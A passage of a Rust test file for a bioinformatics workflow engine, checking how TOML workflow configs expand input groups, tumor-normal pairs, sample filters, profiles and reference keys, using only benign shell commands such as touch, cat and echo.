        .expect("S1 instance");
    assert_eq!(
        s1_rel.input.to_vec(),
        vec![
            "reads/S1_R1.fastq.gz".to_string(),
            "reads/S1_R2.fastq.gz".to_string()
        ],
        "relative pattern keeps emitting relative paths"
    );
}

#[test]
fn input_groups_absolute_outdir_matches_producer_outputs() {
    // Issue #1675: with an ABSOLUTE `out_dir`, an input_groups rule whose
    // pattern is `{config.out_dir}/...` silently dropped even though its
    // producer (the same absolute `out_dir` in its output template)
    // materialized the matching paths. Source 2 (producer outputs) matched
    // the absolute output strings against a `^`-anchored regex built from
    // the SPLIT RELATIVE TAIL of the absolute pattern — never a match — so
    // every input_groups rule vanished from the plan while dry-run still
    // reported `runnable: true`. Parity: the absolute spelling must plan
    // the same DAG as the relative one.
    let dir = tempfile::tempdir().unwrap();
    for file in ["raw/S1_R1.fastq", "raw/S2_R1.fastq"] {
        let path = dir.path().join(file);
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(&path, "x").unwrap();
    }
    let workflow_path = dir.path().join("peaks.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "peaks_abs_outdir"
        sample_pattern = "raw/{sample}_R1.fastq"

        [config]
        out_dir = "results"

        [[rules]]
        name = "call_peaks"
        input = ["raw/{sample}_R1.fastq"]
        output = ["{config.out_dir}/peaks/{sample}.narrowPeak"]
        shell = "touch {output}"

        [[rules]]
        name = "group_peaks"
        input_groups = [
            { pattern = "{config.out_dir}/peaks/{sample}.narrowPeak", group_by = "sample" }
        ]
        output = ["{config.out_dir}/grouped/{sample}.txt"]
        shell = "cat {input} > {output}"
        "#,
    )
    .unwrap();

    // Relative out_dir: the parity baseline (works today).
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();
    assert!(
        config.rules.iter().any(|r| r.name == "group_peaks_S1"),
        "relative out_dir keeps instantiating the input_groups consumer"
    );

    // Absolute out_dir override: the exact #1675 repro shape.
    let out_base = tempfile::tempdir().unwrap();
    let out_abs = out_base.path().join("out");
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.config.insert(
        "out_dir".to_string(),
        toml::Value::String(out_abs.to_string_lossy().to_string()),
    );
    config.expand_wildcards().unwrap();

    for sample in ["S1", "S2"] {
        let name = format!("group_peaks_{sample}");
        let instance = config
            .rules
            .iter()
            .find(|r| r.name == name)
            .unwrap_or_else(|| {
                panic!("absolute out_dir must still instantiate {name} (producer outputs matched)")
            });
        let expected = format!("{}/peaks/{sample}.narrowPeak", out_abs.display());
        assert_eq!(
            instance.input.to_vec(),
            vec![expected],
            "the grouped input must be the producer's absolute output path"
        );
    }
    // The producer still fans out over the auto-discovered sample domain
    // (its `rule.output` keeps the `{config.out_dir}` placeholder by
    // design — config expansion happens at render; the expansion POOL is
    // what the consumer matched against, asserted above via the absolute
    // grouped inputs).
    assert!(
        config
            .rules
            .iter()
            .any(|r| r.name == "call_peaks_auto-discovered_S1"),
        "the producer still fans out with the absolute out_dir override"
    );
}

#[test]
fn input_groups_regular_input_appends_after_group_files() {
    // `input` and `input_groups` coexist: the group files come first in
    // the instance's input list, the declared inputs append after them.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("coexist.oxoflow");
    for file in ["raw/S1_L1_R1.fastq.gz", "raw/S1_L2_R1.fastq.gz"] {
        let path = dir.path().join(file);
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(&path, file).unwrap();
    }
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "coexist"

        [[rules]]
        name = "merge"
        input = ["meta/{sample}.txt"]
        input_groups = [
            { pattern = "raw/{sample}_{lane}_R1.fastq.gz", group_by = "sample" }
        ]
        output = ["merged/{sample}_R1.fastq.gz"]
        shell = "cat {input} > {output}"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();

    let s1 = config
        .rules
        .iter()
        .find(|r| r.name == "merge_S1")
        .expect("S1 instance");
    assert_eq!(
        s1.input.to_vec(),
        vec![
            "raw/S1_L1_R1.fastq.gz".to_string(),
            "raw/S1_L2_R1.fastq.gz".to_string(),
            // Regular inputs append AFTER the group files, expanded with
            // the instance map ({sample} = group key).
            "meta/S1.txt".to_string(),
        ]
    );
}

#[test]
fn input_groups_rejects_invalid_declarations() {
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("invalid.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "invalid"

        [[rules]]
        name = "bad_group_by"
        input_groups = [
            { pattern = "raw/{sample}_{lane}_R1.fastq.gz", group_by = "read" }
        ]
        shell = "echo hi"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    let err = config.expand_wildcards().unwrap_err();
    assert!(
        err.to_string().contains("group_by"),
        "group_by not in pattern must fail: {err}"
    );
}

#[test]
fn from_file_injects_pairs_list_from_pairs() {
    // [[pairs]] is the single source of truth: the engine injects
    // config.pairs_list (a sorted, comma-joined string) exactly like
    // config.samples_list, so rules can reference `{config.pairs_list}`
    // instead of hand-writing `[config] pair_ids = [...]`.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("pairs.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "pairs"

        [[pairs]]
        pair_id = "CASE_002"
        experiment = "EXP_02"
        control = "CTR_02"

        [[pairs]]
        pair_id = "CASE_001"
        experiment = "EXP_01"
        control = "CTR_01"

        [[rules]]
        name = "step1"
        shell = "echo hi"
        "#,
    )
    .unwrap();

    let config = WorkflowConfig::from_file(&workflow_path).unwrap();
    // Sorted, comma-joined — the string `{config.pairs_list}` renders.
    assert_eq!(
        config
            .config
            .get("pairs_list")
            .and_then(toml::Value::as_str),
        Some("CASE_001,CASE_002")
    );
    // resolve_config_list splits the injected list per value.
    assert_eq!(
        config.resolve_config_list("config.pairs_list"),
        Some(vec!["CASE_001".to_string(), "CASE_002".to_string(),])
    );
}

#[test]
fn pair_when_gates_fan_out_per_config_toggle() {
    // A pair with `when` declares no rule instances while the condition is
    // false — one static [[pairs]] table serves profile-switched sample
    // sets (multi-sample chipseq/scrna ports gate extra pairs on a config
    // toggle flipped by `--profile` override).
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"

        [config]
        extended = false

        [[pairs]]
        pair_id = "BASE_001"
        experiment = "EXP_01"
        control = "CTR_01"

        [[pairs]]
        pair_id = "EXTRA_001"
        experiment = "EXP_02"
        control = "CTR_02"
        when = "config.extended"

        [[rules]]
        name = "step1"
        input = ["raw/{pair_id}.fq"]
        output = ["out/{pair_id}.fq"]
        shell = "cp {input[0]} {output[0]}"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();
    // Gated pair excluded: only BASE_001 fans out.
    assert_eq!(
        config
            .rules
            .iter()
            .map(|r| r.name.as_str())
            .collect::<Vec<_>>(),
        vec!["step1_BASE_001"]
    );

    // Flipping the toggle includes the gated pair (re-expand from the
    // preserved templates, the checkpoint re-entry pattern).
    config
        .config
        .insert("extended".to_string(), toml::Value::Boolean(true));
    config.rules = config.rule_templates.clone();
    config.expand_wildcards().unwrap();
    assert_eq!(
        config
            .rules
            .iter()
            .map(|r| r.name.as_str())
            .collect::<Vec<_>>(),
        vec!["step1_BASE_001", "step1_EXTRA_001"]
    );
}

#[test]
fn missing_meta_columns_helper_reports_typos_per_rule() {
    // The plan-time `{meta.<column>}` typo guard (#227 item 2, reported
    // once per column in #375 §1): the per-rule helper collects the
    // columns no metadata row defines, deduplicated in order of first
    // appearance — the caller aggregates across rules.
    use crate::config::missing_meta_columns;
    let known: std::collections::HashSet<String> = ["sample", "strandedness"]
        .iter()
        .map(|s| s.to_string())
        .collect();

    assert_eq!(
        missing_meta_columns(&["{meta.strandedness}"], &known),
        Vec::<&str>::new()
    );
    // Typo'd column, in order of first appearance, deduplicated.
    assert_eq!(
        missing_meta_columns(
            &["{meta.strandness}", "{meta.sample}_{meta.strandness}"],
            &known
        ),
        vec!["strandness"]
    );
    // Multiple distinct typos both surface.
    assert_eq!(
        missing_meta_columns(&["{meta.a}", "{meta.b}"], &known),
        vec!["a", "b"]
    );
    // Shell comments are documentation, not code — a `{meta.id}` mention in
    // a comment (mag ale_spades: `# (bam.name.endsWith('-{meta.id}.bam'))`)
    // must NOT warn.
    assert_eq!(
        missing_meta_columns(
            &["gzip -cd f | bioawk -t '\n# (bam.name.endsWith(\"-{meta.id}.bam\"))\n{ print }'"],
            &known
        ),
        Vec::<&str>::new()
    );
    // The same reference in live code still warns.
    assert_eq!(
        missing_meta_columns(&["filter -i \"{meta.id}\""], &known),
        vec!["id"]
    );
}

#[test]
fn pair_when_unknown_config_keys_reports_typos() {
    // A pair `when` referencing a config key absent from [config]
    // evaluates false — at pair scope that silently drops the pair's
    // whole rule set, so the plan-time typo guard must surface the
    // offending key (warn, never error — the #199 unbound→false stance).
    use crate::config::pair_when_unknown_config_keys;
    let mut config: std::collections::HashMap<String, toml::Value> =
        std::collections::HashMap::new();
    config.insert("extended".to_string(), toml::Value::Boolean(false));

    assert_eq!(
        pair_when_unknown_config_keys("config.extened", &config),
        vec!["extened"]
    );
    assert_eq!(
        pair_when_unknown_config_keys("config.extended", &config),
        Vec::<&str>::new()
    );
    assert_eq!(
        pair_when_unknown_config_keys("true", &config),
        Vec::<&str>::new()
    );
    // Comparison form, nesting, negation — all reference positions count.
    assert_eq!(
        pair_when_unknown_config_keys(
            "(config.extended && !config.missing) || config.other == \"yes\"",
            &config
        ),
        vec!["missing", "other"]
    );
    // One warning per key, in order of first appearance.
    assert_eq!(
        pair_when_unknown_config_keys("config.typo || config.typo", &config),
        vec!["typo"]
    );
}

#[test]
fn from_file_feeds_pair_members_into_samples_list() {
    // [[pairs]] members are samples too: a pairs-only workflow renders
    // {config.samples_list} as a literal before this (live: pair-driven
    // workflow, shell probe showed the unexpanded placeholder) — the
    // consolidated list only collected sample_groups members.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("pairs.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "pairs"

        [[pairs]]
        pair_id = "P1"
        experiment = "T1"
        control = "N1"

        [[pairs]]
        pair_id = "P2"
        experiment = "T2"

        [[rules]]
        name = "step1"
        shell = "echo hi"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();

    // Deduplicated experiment+control names, sorted (merge_comma_list
    // sorts the consolidated list, same as pairs_list).
    assert_eq!(
        config
            .config
            .get("samples_list")
            .and_then(toml::Value::as_str),
        Some("N1,T1,T2")
    );
    assert_eq!(
        config.resolve_config_list("config.samples_list"),
        Some(vec!["N1".to_string(), "T1".to_string(), "T2".to_string(),])
    );
}

#[test]
fn from_file_injects_pairs_list_merging_user_value_and_pairs_file() {
    // Manually declared config.pairs_list entries survive (merged like
    // samples_list) and pairs_file entries are included too.
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(
        dir.path().join("pairs.tsv"),
        "pair_id\texperiment\tcontrol\nP3\tT3\tN3\nP4\tT4\tN4\n",
    )
    .unwrap();
    let workflow_path = dir.path().join("pairs.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "pairs"
        pairs_file = "pairs.tsv"

        [config]
        pairs_list = "P1,P2"

        [[pairs]]
        pair_id = "P2"
        experiment = "T2"
        control = "N2"

        [[rules]]
        name = "step1"
        shell = "echo hi"
        "#,
    )
    .unwrap();

    let config = WorkflowConfig::from_file(&workflow_path).unwrap();
    assert_eq!(
        config
            .config
            .get("pairs_list")
            .and_then(toml::Value::as_str),
        Some("P1,P2,P3,P4")
    );
}

#[test]
fn expand_inputs_resolves_injected_pairs_list_per_pair() {
    // Mirrors the samples_list test: [[pairs]] is the single source of
    // truth and expand_inputs consumes the auto-injected
    // config.pairs_list (a comma-joined string).
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("pairs.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "pairs"

        [[pairs]]
        pair_id = "CASE_001"
        experiment = "EXP_01"
        control = "CTR_01"

        [[pairs]]
        pair_id = "CASE_002"
        experiment = "EXP_02"
        control = "CTR_02"

        [[rules]]
        name = "combine_calls"
        input = []
        expand_inputs = [
            { pattern = "calls/{pair_id}.vcf.gz", variables = { pair_id = "config.pairs_list" } }
        ]
        output = ["calls/cohort.vcf.gz"]
        shell = "bcftools concat {input} -O z -o {output[0]}"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();

    let combine = config
        .rules
        .iter()
        .find(|r| r.name == "combine_calls")
        .expect("combine_calls rule should survive expansion");
    assert_eq!(
        combine.input.to_vec(),
        vec![
            "calls/CASE_001.vcf.gz".to_string(),
            "calls/CASE_002.vcf.gz".to_string(),
        ]
    );
}

#[test]
fn expand_inputs_bare_pair_id_binds_per_instance() {
    // A rule that fans out per pair (its input/output carry {pair_id})
    // and gathers with a bare {pair_id} inside the expand pattern:
    // each instance must pick up ITS OWN pair's files only — the
    // snakemake-style per-sample semantics (paired/tumor-only sinks).
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("perpair.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "perpair"

        [[pairs]]
        pair_id = "p1"
        experiment = "t1"
        control = "n1"

        [[pairs]]
        pair_id = "p2"
        experiment = "t2"

        [[rules]]
        name = "gather_pair"
        input = ["reads/{pair_id}.fq"]
        expand_inputs = [
            { pattern = "calls/{pair_id}.vcf.gz", variables = {} }
        ]
        output = ["done/{pair_id}.done"]
        shell = "touch {output[0]}"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();

    let p1 = config
        .rules
        .iter()
        .find(|r| r.name == "gather_pair_p1")
        .expect("p1 instance survives");
    let p2 = config
        .rules
        .iter()
        .find(|r| r.name == "gather_pair_p2")
        .expect("p2 instance survives");
    assert_eq!(
        p1.input.to_vec(),
        vec!["reads/p1.fq".to_string(), "calls/p1.vcf.gz".to_string()]
    );
    assert_eq!(
        p2.input.to_vec(),
        vec!["reads/p2.fq".to_string(), "calls/p2.vcf.gz".to_string()]
    );
}

#[test]
fn filter_samples_syncs_injected_pairs_list() {
    // --samples filtering drops pairs whose side samples are excluded;
    // config.pairs_list must follow (mirrors the samples_list rewrite).
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("pairs.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "pairs"

        [[pairs]]
        pair_id = "P1"
        experiment = "T1"
        control = "N1"

        [[pairs]]
        pair_id = "P2"
        experiment = "T2"
        control = "N2"

        [[rules]]
        name = "step1"
        shell = "echo hi"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    let (kept, unknown) = config
        .filter_samples(&["T1".to_string(), "N1".to_string()])
        .unwrap();
    // Pair members are selectable samples themselves (pairs-only workflow).
    assert_eq!(kept, vec!["T1", "N1"]);
    assert!(unknown.is_empty());
    assert_eq!(config.pairs.len(), 1);
    assert_eq!(
        config
            .config
            .get("pairs_list")
            .and_then(toml::Value::as_str),
        Some("P1")
    );
}

#[test]
fn filter_samples_clears_injected_lists_when_everything_dropped() {
    // A filter that drops EVERY pair/sample must clear the injected
    // pairs_list/samples_list — expand_inputs resolving against the
    // stale list would target rules that no longer exist.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("pairs.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "pairs"

        [[pairs]]
        pair_id = "P1"
        experiment = "T1"
        control = "N1"

        [[rules]]
        name = "step1"
        shell = "echo hi"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    assert_eq!(
        config
            .config
            .get("pairs_list")
            .and_then(toml::Value::as_str),
        Some("P1")
    );
    let (kept, _) = config.filter_samples(&["T9".to_string()]).unwrap();
    assert!(kept.is_empty());
    assert!(config.pairs.is_empty());
    assert_eq!(
        config
            .config
            .get("pairs_list")
            .and_then(toml::Value::as_str),
        Some("")
    );
}

#[test]
fn from_file_injects_paired_pairs_list_and_count() {
    // #881: pairs with a non-empty control form the "paired" subset —
    // injected as config.paired_pairs_list (sorted, comma-joined) and
    // config.paired_pairs_count (integer) so cohort aggregation rules can
    // fan out over paired pairs only and gate on the count. TSV/CSV rows
    // keep blank control cells as Some(""), so "paired" means a non-empty
    // control string, not merely Some.
    let dir = tempfile::tempdir().unwrap();
    std::fs::write(
        dir.path().join("pairs.tsv"),
        // TSV blank control cell → Some(""): tumor-only.
        "pair_id\texperiment\tcontrol\nP4\tT4\t\n",
    )
    .unwrap();
    let workflow_path = dir.path().join("pairs.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "pairs"
        pairs_file = "pairs.tsv"

        [[pairs]]
        pair_id = "P1"
        experiment = "T1"
        control = "N1"

        [[pairs]]
        pair_id = "P2"
        experiment = "T2"

        [[pairs]]
        pair_id = "P3"
        experiment = "T3"
        control = "N3"

        [[rules]]
        name = "step1"
        shell = "echo hi"
        "#,
    )
    .unwrap();

    let config = WorkflowConfig::from_file(&workflow_path).unwrap();
    // Inline TOML pairs: P1 (control set), P2 (None → tumor-only); TSV: P4
    // (Some("") → tumor-only).
    assert_eq!(
        config
            .config
            .get("paired_pairs_list")
            .and_then(toml::Value::as_str),
        Some("P1,P3")
    );
    assert_eq!(
        config
            .config
            .get("paired_pairs_count")
            .and_then(toml::Value::as_integer),
        Some(2)
    );
    // Expandable per value for expand_inputs fan-out.
    assert_eq!(
        config.resolve_config_list("config.paired_pairs_list"),
        Some(vec!["P1".to_string(), "P3".to_string(),])
    );
}

#[test]
fn from_file_paired_pairs_count_zero_for_tumor_only_cohort() {
    // #881 shape 2: a cohort with NO controls injects an empty
    // paired_pairs_list (not omitted) and count 0, so
    // `when = "config.paired_pairs_count != 0"` (unquoted rhs — the
    // comparison evaluator parses an integer rhs directly) distinguishes a
    // tumor-only cohort from a paired one without a manual mode flag.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("pairs.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "pairs"

        [[pairs]]
        pair_id = "P1"
        experiment = "T1"

        [[rules]]
        name = "step1"
        shell = "echo hi"
        "#,
    )
    .unwrap();

    let config = WorkflowConfig::from_file(&workflow_path).unwrap();
    assert_eq!(
        config
            .config
            .get("paired_pairs_list")
            .and_then(toml::Value::as_str),
        Some("")
    );
    assert_eq!(
        config
            .config
            .get("paired_pairs_count")
            .and_then(toml::Value::as_integer),
        Some(0)
    );
}

#[test]
fn expand_inputs_resolves_injected_paired_pairs_list() {
    // #881: a cohort aggregation rule fans out over paired pairs only —
    // in a mixed cohort the tumor-only pairs' producers are when-skipped,
    // so expanding over all of pairs_list references unproducible inputs.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("pairs.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "pairs"

        [[pairs]]
        pair_id = "CASE_001"
        experiment = "EXP_01"
        control = "CTR_01"

        [[pairs]]
        pair_id = "CASE_002"
        experiment = "EXP_02"

        [[rules]]
        name = "fit_cohort"
        input = []
        expand_inputs = [
            { pattern = "ascat/{pair_id}/purity_ploidy.tsv", variables = { pair_id = "config.paired_pairs_list" } }
        ]
        output = ["ascat/cohort_purity_ploidy.tsv"]
        shell = "cat {input} > {output[0]}"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config.apply_defaults();
    config.expand_wildcards().unwrap();

    let fit = config
        .rules
        .iter()
        .find(|r| r.name == "fit_cohort")
        .expect("fit_cohort rule should survive expansion");
    assert_eq!(
        fit.input.to_vec(),
        vec!["ascat/CASE_001/purity_ploidy.tsv".to_string(),]
    );
}

#[test]
fn filter_samples_syncs_injected_paired_pairs_list() {
    // --samples filtering must rewrite the paired subset (#881) alongside
    // pairs_list, including clearing both when the last paired pair drops.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("pairs.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "pairs"

        [[pairs]]
        pair_id = "P1"
        experiment = "T1"
        control = "N1"

        [[pairs]]
        pair_id = "P2"
        experiment = "T2"
        control = "N2"

        [[rules]]
        name = "step1"
        shell = "echo hi"
        "#,
    )
    .unwrap();

    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    let (kept, _) = config
        .filter_samples(&["T1".to_string(), "N1".to_string()])
        .unwrap();
    assert_eq!(kept, vec!["T1", "N1"]);
    assert_eq!(
        config
            .config
            .get("paired_pairs_list")
            .and_then(toml::Value::as_str),
        Some("P1")
    );
    assert_eq!(
        config
            .config
            .get("paired_pairs_count")
            .and_then(toml::Value::as_integer),
        Some(1)
    );

    // Dropping the surviving pair's control side empties the subset.
    let (kept, _) = config.filter_samples(&["T9".to_string()]).unwrap();
    assert!(kept.is_empty());
    assert_eq!(
        config
            .config
            .get("paired_pairs_list")
            .and_then(toml::Value::as_str),
        Some("")
    );
    assert_eq!(
        config
            .config
            .get("paired_pairs_count")
            .and_then(toml::Value::as_integer),
        Some(0)
    );
}

#[test]
fn sync_paired_pairs_config_rederives_omitted_keys_after_parse() {
    // The web resolved-workflow snapshot omits the two engine-computed
    // paired keys (a `[config]` declaration is rejected, #1838); the string
    // `parse` path never derives them, so the reload calls
    // `sync_paired_pairs_config` to restore exactly what `from_file`
    // injected — including the empty/0 tumor-only shape and the sorted
    // order.
    let dir = tempfile::tempdir().unwrap();
    let wf_path = dir.path().join("paired.oxoflow");
    std::fs::write(
        &wf_path,
        r#"
        [workflow]
        name = "paired"

        [[pairs]]
        pair_id = "P3"
        experiment = "T3"
        control = "N3"

        [[pairs]]
        pair_id = "P2"
        experiment = "T2"

        [[pairs]]
        pair_id = "P1"
        experiment = "T1"
        control = "N1"

        [[rules]]
        name = "gated"
        when = "config.paired_pairs_count != 0"
        shell = "echo {config.paired_pairs_list}"
        "#,
    )
    .unwrap();
    let loaded = WorkflowConfig::from_file(&wf_path).unwrap();
    assert_eq!(
        loaded
            .config
            .get("paired_pairs_list")
            .and_then(toml::Value::as_str),
        Some("P1,P3"),
        "precondition: from_file injects the sorted paired subset"
    );
    let mut snapshot_toml = loaded.clone();
    snapshot_toml.includes.clear();
    for (key, _) in ENGINE_PAIRED_CONFIG_KEYS {
        snapshot_toml.config.remove(key);
    }
    let snapshot = toml::to_string(&snapshot_toml).expect("snapshot serializes");
    let doc: toml::Value = toml::from_str(&snapshot).expect("snapshot is TOML");
    let cfg = doc.get("config").and_then(toml::Value::as_table);
    assert!(
        cfg.is_none_or(
            |t| !t.contains_key("paired_pairs_list") && !t.contains_key("paired_pairs_count")
        ),
        "snapshot [config] must omit the engine-computed paired keys:\n{snapshot}"
    );

    // Raw `parse` accepts the snapshot but carries no derived paired keys.
    let bare = WorkflowConfig::parse(&snapshot).expect("snapshot reparses");
    assert!(
        !bare.config.contains_key("paired_pairs_list")
            && !bare.config.contains_key("paired_pairs_count"),
        "parse must not inject derived keys"
    );
    assert!(
        crate::executor::process::condition_statically_disabled(
            "config.paired_pairs_count != 0",
            &bare.config,
            None
        ),
        "without the derived count a `!= 0` gate must not be judged false"
    );

    // The reload helper restores the keys from the serialized [[pairs]].
    let mut reloaded = bare;
    reloaded.sync_paired_pairs_config();
    assert_eq!(
        reloaded
            .config
            .get("paired_pairs_list")
            .and_then(toml::Value::as_str),
        Some("P1,P3")
    );
    assert_eq!(
        reloaded
            .config
            .get("paired_pairs_count")
            .and_then(toml::Value::as_integer),
        Some(2)
    );
    assert!(
        !crate::executor::process::condition_statically_disabled(
            "config.paired_pairs_count != 0",
            &reloaded.config,
            None
        ),
        "the restored count keeps the gate live"
    );

    // Tumor-only cohort: both keys exist as "" / 0 after the re-sync.
    let mut tumor_only = reloaded;
    tumor_only
        .pairs
        .retain(|p| p.control.as_deref().is_none_or(str::is_empty));
    tumor_only.sync_paired_pairs_config();
    assert_eq!(
        tumor_only
            .config
            .get("paired_pairs_list")
            .and_then(toml::Value::as_str),
        Some("")
    );
    assert_eq!(
        tumor_only
            .config
            .get("paired_pairs_count")
            .and_then(toml::Value::as_integer),
        Some(0)
    );
    assert!(
        crate::executor::process::condition_statically_disabled(
            "config.paired_pairs_count != 0",
            &tumor_only.config,
            None
        ),
        "a 0 count gates the paired-only rule off"
    );
}

#[test]
fn sync_paired_pairs_config_overwrites_stale_values() {
    // The helper is authoritative: a stale value left in `config` (for
    // example a leftover from an older snapshot) is overwritten, never
    // union-merged into the computed list.
    let toml = r#"
        [workflow]
        name = "overwrite"

        [[pairs]]
        pair_id = "P1"
        experiment = "T1"
        control = "N1"

        [[rules]]
        name = "step1"
        shell = "echo hi"
        "#;
    let mut config = WorkflowConfig::parse(toml).expect("parse");
    config.config.insert(
        "paired_pairs_list".to_string(),
        toml::Value::String("STALE".into()),
    );
    config
        .config
        .insert("paired_pairs_count".to_string(), toml::Value::Integer(99));
    config.sync_paired_pairs_config();
    assert_eq!(
        config
            .config
            .get("paired_pairs_list")
            .and_then(toml::Value::as_str),
        Some("P1")
    );
    assert_eq!(
        config
            .config
            .get("paired_pairs_count")
            .and_then(toml::Value::as_integer),
        Some(1)
    );
}

#[test]
fn override_sample_groups_syncs_injected_paired_pairs_list() {
    // The override path drops pairs whose sides are not selected; the
    // paired subset must follow via the shared `sync_paired_pairs_config`
    // helper rather than keep a stale list.
    let dir = tempfile::tempdir().unwrap();
    let workflow_path = dir.path().join("pairs.oxoflow");
    std::fs::write(
        &workflow_path,
        r#"
        [workflow]
        name = "pairs"

        [[pairs]]
        pair_id = "P1"
        experiment = "T1"
        control = "N1"

        [[pairs]]
        pair_id = "P2"
        experiment = "T2"
        control = "N2"

        [[rules]]
        name = "step1"
        shell = "echo hi"
        "#,
    )
    .unwrap();
    let mut config = WorkflowConfig::from_file(&workflow_path).unwrap();
    config
        .override_sample_groups(vec![SampleGroup {
            name: "cohort".to_string(),
            samples: vec!["T1".to_string(), "N1".to_string()],
            metadata: HashMap::new(),
        }])
        .unwrap();
    assert_eq!(
        config
            .config
            .get("paired_pairs_list")
            .and_then(toml::Value::as_str),
        Some("P1")
    );
    assert_eq!(
        config
            .config
            .get("paired_pairs_count")
            .and_then(toml::Value::as_integer),
        Some(1)
    );
}

#[test]
fn merge_profile_tolerates_quoted_threads_in_defaults() {
    // Profiles historically tolerated quoted numerics in [defaults]
    // (`threads = "16"`): coercion keeps that tolerance, while a
    // genuinely wrong type still fails with the same clear error.
    let toml = r#"
        [workflow]
        name = "test"
        version = "1.0.0"
        profile_mode = "override"

        [defaults]
        threads = 8

        [[rules]]
        name = "step1"
        shell = "echo hi"
    "#;
    let mut config = WorkflowConfig::parse(toml).unwrap();
    let profile: toml::Value = toml::from_str(
        r#"
        [defaults]
        threads = "16"
        "#,
    )
    .unwrap();
    config.merge_profile(&profile).unwrap();
    config.apply_defaults();
    assert_eq!(config.rules[0].threads, Some(16));

    let bad: toml::Value = toml::from_str(
        r#"
        [defaults]
        threads = "lots"
        "#,
    )
    .unwrap();
    let err = WorkflowConfig::parse(toml).unwrap().merge_profile(&bad);
    assert!(err.is_err(), "non-numeric quoted threads must fail");
}

#[test]
fn values_name_colliding_with_executor_placeholder_rejected() {
    // A [[values]] table named like an executor placeholder (`input`,
    // `output`, `log`, `threads`, `memory`) would replace the
    // placeholder in every rule's shell — parse/validate must reject it
    // (issue #760: the check used to live only in expand_wildcards, so
    // the web accepted the run and failed post-spawn).
    for name in ["input", "output", "log", "threads", "memory"] {
        let toml = format!(
            r#"
            [workflow]
            name = "test"
            version = "1.0.0"

            [[values]]
            name = "{name}"
            values = ["a", "b"]

            [[rules]]
            name = "step1"
            output = ["out.txt"]
            shell = "echo hi"
            "#
        );
        let err = WorkflowConfig::parse(&toml).expect_err("parse must reject");
        let message = err.to_string();
        assert!(
            message.contains("collides with a built-in wildcard"),
            "{name}: {message}"
        );
    }
}

#[test]
fn reference_keyed_injection_resolves_cross_references_any_order() {
    // A reference whose output embeds another reference's keyed config
    // resolves regardless of declaration order (fixpoint expansion).
    let toml = r#"
        [workflow]
        name = "t"
        version = "1.0.0"

        [[references]]
        name = "genome_bwa"
        source = "refs/genome.fa"
        output = "{config.genome}.bwt"
        build = "bwa_index"

        [[references]]
        name = "genome"
        source = "refs/genome.fa"
        output = "refs/genome.fa"
        build = "cp refs/genome.fa refs/genome.fa.idx"

        [[rules]]
        name = "step1"
        shell = "echo hi"
    "#;
    let config = WorkflowConfig::parse(toml).unwrap();
    assert_eq!(
        config
            .config
            .get("genome_bwa")
            .and_then(toml::Value::as_str),
        Some("refs/genome.fa.bwt"),
        "cross-reference must expand despite later declaration"
    );
}

#[test]
fn scatter_keeps_values_bindings_for_expand_inputs() {
    // scatter renames the instance, which used to orphan the per-name
    // [[values]] bindings — expand_inputs patterns referencing the
    // value stayed literal. The bindings must ride along.
    let toml = r#"
        [workflow]
        name = "t"
        version = "1.0.0"

        [[values]]
        name = "assembler"
        values = ["spades"]

        [[rules]]
        name = "combine"
        scatter = { variable = "b", values = ["1", "2"] }
